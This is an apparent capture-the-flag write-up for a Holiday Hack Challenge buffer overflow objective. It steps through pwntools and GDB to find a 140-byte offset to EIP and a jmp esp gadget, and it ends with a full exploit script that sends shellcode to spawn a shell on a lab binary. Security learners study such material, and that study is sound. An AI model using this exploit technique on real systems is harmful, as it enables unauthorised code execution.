# OBJECTIVE 9 - Buffer Overflow #
| | |
|---|---|
| **Difficulty** | ❄️❄️❄️ |
| **Category** | Binary exploitation (stack overflow) |
| **Tools** | pwntools, GDB |
| **Weakness (CWE)** | [CWE-121 — Stack Buffer Overflow](https://cwe.mitre.org/data/definitions/121.html) · report finding [**NP-09**](PENTEST-REPORT.md#np-09) |
[Direct Link](https://buffer-overflow.2026.holidayhackchallenge.com/)


## OBJECTIVE : ##
>Ginger Breddie in the Subterranean Chamber has the same program in a test harness, and it takes more input than it should. Finish Poinsettia's Reversing Introduction first, then ride the overflow.

#
## HINT: ##
<details>
  <summary>Hint provided for Objective 8</summary>
 
>-	Answer the program's setup prompts the same way that unlocked Poinsettia's debug path. Then find exactly how many bytes reach the saved return address: a cyclic pattern turns the crash address into an exact offset.

</details>

#

## PROCEDURE : ##

This time we are presented with the **Buffer Overflow Learning Platform** which looks pretty similar to the [Binary Analysis Learning Platform](https://reversing.2026.holidayhackchallenge.com/) from the [previous objective](OBJECTIVE%2008%20-%20%20Reversing%20Introduction.md) and we are beign guided step-by-step through this one too.

### Step 1: Identify the Architecture ###
>Before we can exploit a binary, we need to understand what it is to set the correct context. Let's start by identifying the architecture of the binary. The binary in question is at /opt/target_binary. Use the code snippet below in the Exploit tab to load the binary with pwntools and print its architecture.
>`from pwn import *
>elf = ELF('/opt/target_binary')`

This time around we have an 'Exploit Editor' which accepts python code.  Step 1 is simple enough - copy and paste the provided code and the output gives us:
```console
[*] '/opt/target_binary'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x8048000)
    Stack:      Executable
    RWX:        Has RWX segments
    Stripped:   No
```

### Step 2: Connect to the Binary ###
>Let's start by running the binary and seeing what it outputs.
>Write a pwntools script in the Exploit tab that starts the process and receives its initial output.
>Click Run in the Exploit tab to execute your script. What program does this binary claim to be?
>`from pwn import *
>p = process('/opt/target_binary') # <-- Add this line to start the process
>print(p.recvall(timeout=2).decode()) # <-- Add this line to receive lines from the process and print the initial output`

Once again - copy & paste to get the following output:
```console
[x] Starting local process '/opt/target_binary'
[+] Starting local process '/opt/target_binary': pid 13403
[x] Receiving all data
[x] Receiving all data: 0B
[x] Receiving all data: 139B
[+] Receiving all data: Done (139B)
[*] Stopped process '/opt/target_binary' (pid 13403)
Hardware diagnostic program
=========================================

Available choices:
1. Information
2. Scan Hardware Changes
0. Exit
```

This looks familiar - it's the user menu from the [previous objective](OBJECTIVE%2008%20-%20%20Reversing%20Introduction.md).

### Step 3: Navigate to the Vulnerable Function ###
>The binary has a hidden debug menu. The input check is: (user_input % 42) == 0,
>so sending 42 unlocks the debug menu. From there, option 2 takes you to
>the vulnerable `func_block_verification` function.
>Use `sendline(b'')` to send input to the process to navigate through the menu.

We can simply pass on user inputs using `p.sendline()` before retrieving the output to navigate through the menus - so the following code gets us to the `Block Verification` user input prompt:
```python
from pwn import *
p = process('/opt/target_binary') 
p.sendline(b'42')
p.sendline(b'2')
print(p.recvall(timeout=2).decode()) 
```

### Step 4: Crash the Binary! ###
>The binary is vulnerable to a stack buffer overflow.
>Time to overflow the buffer and cause a segmentation fault. The source buffer allows 512 bytes of user input,
>but the destination buffer inside `func_block_verification` is only **128 bytes**, but `strcpy`
>will copy everything you give it. Send 200 'A' bytes and watch it crash.
>Look for **"Segmentation fault"** in the exploit output. That means you've
>overwritten the saved return address on the stack!

This step is pretty straightforward too - just add a single line before the `p.revcall` command that submits 200x `A` characters as input:  `p.sendline(b'A'*200)`

### Step 5: Attach GDB to See the Registers ###
>Now confirming the vulnerability, we need to find the exact offset to EIP (the instruction pointer) so we can control it precisely. This is where GDB comes in.
>Add `gdb.attach(p)` to your script before sending the payload. The platform will intercept this call and run GDB in batch mode, capturing register state at
the crash. A GDB Output panel will appear on the right showing the results.

>Look at the GDB Output panel. What value is stored in the eip register when it crashes?

>`from pwn import *
p = process('/opt/target_binary')
gdb.attach(p)          # <-- Add this line!
p.sendline(b'42')
p.sendline(b'2')
payload = b'A' * 200
p.sendline(payload)
p.recvall(timeout=3)`

Copy and paste the provided code snippet again and we see a **GDB Output** on the right hand side of the screen.
<img width="770" height="350" alt="image" src="https://github.com/user-attachments/assets/fefb914e-6494-4c72-a17b-06c0948375f8" />


### Step 6: Find the Exact Offset to EIP ###
>Instead of 'A' * 200, use pwntools' `cyclic(200)` to generate a unique De Bruijn pattern. Each 4-byte sequence in the pattern is unique, so you can identify exactly
which bytes landed in EIP.

>In the GDB panel, note the value in eip (the fault address the CPU tried to jump to). Then compute: `cyclic_find(0x<value_in_eip>)`. What is the offset? (enter just the number)


Run the following code:

```python
from pwn import *
p = process('/opt/target_binary')
gdb.attach(p)          # <-- Add this line!
p.sendline(b'42')
p.sendline(b'2')
payload = cyclic(200)
p.sendline(payload)
p.recvall(timeout=3)
```
Look at the first message in the GDB Output Panel: 
```console
Program received signal SIGSEGV, Segmentation fault.
0x6261616b in ?? ()
```

This means that the value inside EIP is `0x6261616b` which translates to `kaab` in ASCII (Assuming little-endian memory order)
In the exploit output we can see that the `cyclic` function generated the string `aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab` and if we look closely we can see that the string includes the `kaab` pattern that ended up in the EIP.  Rather than counting characters by hand we can add the following line to the end of our python code to claculate the offset in characters we need to place an arbitrary value in EIP:

```python
print(f"Offset: {cyclic_find(0x6261616b)}")
```

This conveniently gives us the following output:
```console
Offset: 140
```

### Step 7: Find the Exact Offset to ESP ###
>We need to put our payload somewhere in memory and then jump to it. A common technique is to jump to the stack, where our input is. To do that, we need to find the offset to ESP (the stack pointer) at the time of the crash. Use the same cyclic pattern and GDB output to find the value in ESP and compute the offset with cyclic_find(). What is the offset to ESP? (enter just the number)

So now this step should be easy as it's the same exact procedure as in Step 6 - but this time we're calculating the offset to ESP instead of EIP.  However, there is a significant difference; ESP is a pointer and it will point at the register that contains part of the De Bruijn sequence we are generating, rather than having the sequence shown in ESP itself.

When I ran the python script again and caused the program to crash, ESP contained the value `0xffe420a0` and register `0xffe420a0` contained the value `0x6261616c` which translates to `laab` in ASCII and is also part of the string we passed to the program.

So now we can add `print(f"Offset ESP: {cyclic_find(0x6261616c)}")` to our Python code to get the offset to the register that ESP is pointing to, which gives us: `Offset ESP: 144`


### Step 8: Control EIP — Own the Return Address ###
>Controlling EIP means you control where the program will jump after the function returns. This is the core of stack-based exploitation. Now that you know the offset is 140 bytes, you can craft a payload that puts a controlled value directly into EIP. However we need an instruction pointer value to jump to. Find a useful address in the binary that instructs the CPU to jump to the stack (where your payload is). The `func_trampoline` function has a `jmp esp` instruction, which is perfect for this. Find its address and submit it as the answer.

I had to look at the provided hint for this one - but if you know the right commands to use, it's quote simple.  Just run the following python code to get the address of the `jmp esp` instruction:
```python
from pwn import *
elf =  ELF('/opt/target_binary')
jmp_esp = next(elf.search(asm('jmp esp')))
print(jmp_esp)
```

The script returns: `134517280` which wen converted to hex give us the address we're looking for: `0x8049220`


### Step 9: Craft a Final Exploit Payload ###
>Now that you know the offset to EIP and have a useful gadget address, craft a final payload that overwrites EIP with the address of `jmp esp` and then places some shellcode on the stack after it. Use pwntools' `asm(shellcraft.sh())` to generate your shellcode. Remember to add `p.interactive()` at the end of your script when you run your final exploit. If it runs it should spawn a shell (you'll see a new prompt in the output).

>💡 **Hint:** Your payload should look like: `b'A' * 140 + p32(0x8049220) + asm(shellcraft.sh())`. Make sure to define `elf` as `ELF('/opt/target_binary')` at the top of your script, and add `p.interactive()` at the end. p.recevall(timeout=2) is not needed if you use p.interactive(), as it will give you an interactive shell session.


Now it's time to put everything together to construct our payload in pwntools:

```python
from pwn import *
elf =  ELF('/opt/target_binary')
p = process('/opt/target_binary')

p.sendline(b'42') #unlock debug menu
p.sendline(b'2') # select vulnerable 'block verification' function

#construct payload from elements:
offset = 140
jmp_esp = 0x08049220
shellcode = asm(shellcraft.sh())
payload = (b'A' * offset + p32(jmp_esp) + shellcode)
#####

p.sendline(payload) # send the payload
p.interactive() #launch interactive shell prompt
```


<img width="1299" height="808" alt="image" src="https://github.com/user-attachments/assets/af7706b3-9cf8-42a0-8f93-3c7623288b23" />


#
[<<< Previous Objective (08 - Reversing Introduction)](OBJECTIVE%2008%20-%20%20Reversing%20Introduction.md)|.........................................................| [Next Objective (10 - 3D Jigsaw Pyramid) >>>](OBJECTIVE%2010%20-%203D%20Jigsaw%20Pyramid.md)|
:-|--|-:

